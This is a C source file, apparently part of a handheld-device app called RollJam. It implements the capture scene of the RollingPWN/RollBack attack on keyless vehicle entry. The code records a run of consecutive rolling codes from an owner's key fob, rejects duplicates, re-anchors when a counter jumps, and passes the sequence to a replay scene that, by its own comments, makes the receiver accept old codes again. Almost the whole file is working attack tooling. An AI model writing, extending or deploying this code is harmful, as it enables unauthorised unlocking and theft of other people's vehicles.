#include "rolljam_scene.h"
#include "../helpers/rolljam_receiver.h"
#include "../helpers/rolljam_decode.h"
#include <stdio.h>
#include <string.h>

// RollingPWN / RollBack capture: record N consecutive rolling codes from the
// owner's fob (no jamming). Replaying that ordered sequence later rolls the
// receiver's counter window so previously-seen codes are accepted again.
//
// Capture integrity (the whole attack depends on it):
//  - The RX runs CONTINUOUSLY across the whole sequence; the one-time squelch
//    seed is held for every slot so detection stays consistent.
//  - Between accepted codes the capture is DISARMED until the fob signal drops
//    back below squelch for RELEASE_QUIET_TICKS, i.e. the key is released. A
//    fob's own multi-frame burst can therefore never fill two slots with the
//    same counter.
//  - When the protocol decodes a rolling counter, continuity is ENFORCED: a
//    duplicate counter is rejected + retried; a non-(prev+1) counter means a
//    press was missed (the fob counter only climbs, so the gap can't be filled)
//    so the run is re-anchored on the newest code as slot 0 and collection
//    continues from there. Undecodable protocols fall back to the release guard.

#define RELEASE_QUIET_TICKS 25 // ~250 ms sub-squelch at the 10 ms timer = released

static bool     s_seeding          = false;
static bool     s_awaiting_release = false;
static uint16_t s_quiet_ticks      = 0;

static void rollingpwn_draw(RollJamApp* app) {
    char line[32];
    widget_reset(app->widget);
    widget_add_string_element(
        app->widget, 64, 2, AlignCenter, AlignTop, FontPrimary, "RollingPWN");

    snprintf(line, sizeof(line), "Captured %d / %d", (int)app->pwn_captured, (int)app->pwn_target);
    widget_add_string_element(
        app->widget, 64, 18, AlignCenter, AlignTop, FontSecondary, line);

    char rxl[28];
    snprintf(rxl, sizeof(rxl), "%s  %d dBm",
             app->radio_is_external ? hw_names[app->hw_index] : "Int",
             (int)rolljam_capture_get_rssi());
    widget_add_string_element(
        app->widget, 64, 32, AlignCenter, AlignTop, FontSecondary, rxl);

    const char* hint = s_seeding         ? "Calibrating..." :
                       s_awaiting_release ? "RELEASE KEY" :
                                            "PRESS KEYFOB";
    widget_add_string_element(
        app->widget, 64, 44, AlignCenter, AlignTop, FontPrimary, hint);
    widget_add_string_element(
        app->widget, 64, 56, AlignCenter, AlignTop, FontSecondary, "[BACK] cancel");
}

// Disarm the live RX and wait for the fob to be released before the next slot.
static void begin_release_wait(RollJamApp* app, uint8_t slot) {
    rolljam_capture_retarget(&app->pwn_seq[slot]);
    rolljam_capture_set_armed(false);
    s_awaiting_release = true;
    s_quiet_ticks      = 0;
}

static void rollingpwn_capture_timer_callback(void* context) {
    RollJamApp* app = context;
    rolljam_capture_sample_rssi(app);

    static uint8_t redraw = 0;
    if(++redraw >= 4) { // refresh the live RSSI / hint ~every 120 ms
        redraw = 0;
        rollingpwn_draw(app);
    }

    if(s_seeding) {
        if(rolljam_capture_seed_ready()) {
            s_seeding = false;
            rollingpwn_draw(app);
        }
        return;
    }

    if(app->pwn_captured >= app->pwn_target) return;

    if(s_awaiting_release) {
        if(rolljam_capture_signal_present()) {
            s_quiet_ticks = 0;
        } else if(++s_quiet_ticks >= RELEASE_QUIET_TICKS) {
            s_awaiting_release = false;
            rolljam_capture_set_armed(true); // ready for the next press
        }
        return;
    }

    if(app->pwn_seq[app->pwn_captured].size >= 20 &&
       rolljam_signal_is_valid(&app->pwn_seq[app->pwn_captured])) {
        view_dispatcher_send_custom_event(app->view_dispatcher, RollJamEventPwnCaptured);
    }
}

void rolljam_scene_rollingpwn_capture_on_enter(void* context) {
    RollJamApp* app = context;

    if(app->pwn_target == 0 || app->pwn_target > ROLLJAM_PWN_MAX) {
        app->pwn_target = pwn_count_values[app->pwn_count_index];
    }
    app->pwn_captured  = 0;
    s_seeding          = true; // hold acceptance until the squelch is seeded
    s_awaiting_release = false;
    s_quiet_ticks      = 0;

    rolljam_radio_open(app);
    rollingpwn_draw(app);
    view_dispatcher_switch_to_view(app->view_dispatcher, RollJamViewWidget);

    // One continuous RX for the whole sequence (seed persists across slots).
    rolljam_pwn_capture_start(app, 0);
    notification_message(app->notification, &sequence_blink_blue_100);

    FuriTimer* timer =
        furi_timer_alloc(rollingpwn_capture_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(timer, 10); // fast enough to catch a brief fob RSSI burst
    scene_manager_set_scene_state(app->scene_manager, RollJamSceneRollingPwnCapture, (uint32_t)timer);

    FURI_LOG_I(TAG, "RollingPWN: capturing %d consecutive codes", (int)app->pwn_target);
}

bool rolljam_scene_rollingpwn_capture_on_event(void* context, SceneManagerEvent event) {
    RollJamApp* app = context;

    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == RollJamEventPwnCaptured) {
            uint8_t slot = app->pwn_captured;
            rolljam_capture_set_armed(false); // freeze the ISR while we validate

            if(!rolljam_signal_is_valid(&app->pwn_seq[slot])) {
                FURI_LOG_W(TAG, "RollingPWN: false capture on slot %d, retrying", (int)slot);
                rolljam_capture_retarget(&app->pwn_seq[slot]);
                rolljam_capture_set_armed(true); // noise, nothing accepted: retry now
                return true;
            }

            // Decode-verify BEFORE cleanup quantises the timing.
            rolljam_decode_describe(
                &app->pwn_seq[slot], app->decode_info[slot], sizeof(app->decode_info[slot]),
                &app->decode_cnt[slot], &app->decode_has_cnt[slot]);
            if(app->decode_info[slot][0] == '\0')
                snprintf(app->decode_info[slot], sizeof(app->decode_info[slot]), "raw/undecoded");

            // Consecutive-counter enforcement (decodable protocols only).
            if(slot > 0 && app->decode_has_cnt[slot] && app->decode_has_cnt[slot - 1]) {
                uint32_t prevc = app->decode_cnt[slot - 1];
                uint32_t curc  = app->decode_cnt[slot];
                if(curc == prevc) {
                    FURI_LOG_W(TAG, "RollingPWN: dup cnt %lu on slot %d, retry",
                               (unsigned long)curc, (int)slot);
                    app->pwn_seq[slot].size   = 0;
                    app->pwn_seq[slot].valid  = false;
                    app->decode_info[slot][0] = '\0';
                    app->decode_has_cnt[slot] = false;
                    notification_message(app->notification, &sequence_blink_red_100);
                    begin_release_wait(app, slot);
                    rollingpwn_draw(app);
                    return true;
                }
                if(curc != prevc + 1) {
                    FURI_LOG_W(TAG, "RollingPWN: cnt %lu != %lu+1 — re-anchor run",
                               (unsigned long)curc, (unsigned long)prevc);
                    if(slot != 0) {
                        memcpy(&app->pwn_seq[0], &app->pwn_seq[slot], sizeof(RawSignal));
                        memcpy(app->decode_info[0], app->decode_info[slot],
                               sizeof(app->decode_info[0]));
                        app->decode_cnt[0]     = app->decode_cnt[slot];
                        app->decode_has_cnt[0] = app->decode_has_cnt[slot];
                    }
                    rolljam_signal_cleanup(&app->pwn_seq[0]);
                    app->pwn_seq[0].valid = true;
                    app->pwn_captured     = 1;
                    notification_message(app->notification, &sequence_blink_yellow_100);
                    begin_release_wait(app, 1);
                    rollingpwn_draw(app);
                    return true;
                }
            }

            // Accept.
            rolljam_signal_cleanup(&app->pwn_seq[slot]);
            app->pwn_seq[slot].valid = true;
            app->pwn_captured++;
            notification_message(app->notification, &sequence_success);
            FURI_LOG_I(TAG, "RollingPWN: code %d/%d captured (size=%d) [%s]",
                       (int)app->pwn_captured, (int)app->pwn_target,
                       (int)app->pwn_seq[slot].size, app->decode_info[slot]);

            if(app->pwn_captured >= app->pwn_target) {
                rolljam_capture_stop(app);
                scene_manager_next_scene(app->scene_manager, RollJamSceneRollingPwnReplay);
                return true;
            }

            // Wait for key release, then arm the next consecutive slot.
            begin_release_wait(app, app->pwn_captured);
            rollingpwn_draw(app);
            return true;
        }
    } else if(event.type == SceneManagerEventTypeBack) {
        FURI_LOG_I(TAG, "RollingPWN capture: cancelled");
        rolljam_capture_stop(app);
        rolljam_radio_close(app);
        scene_manager_search_and_switch_to_another_scene(app->scene_manager, RollJamSceneMenu);
        return true;
    }
    return false;
}

void rolljam_scene_rollingpwn_capture_on_exit(void* context) {
    RollJamApp* app = context;
    FuriTimer* timer =
        (FuriTimer*)scene_manager_get_scene_state(app->scene_manager, RollJamSceneRollingPwnCapture);
    if(timer) {
        furi_timer_stop(timer);
        furi_timer_free(timer);
    }
    if(app->raw_capture_active) rolljam_capture_stop(app);
    s_seeding          = false;
    s_awaiting_release = false;
    widget_reset(app->widget);
}
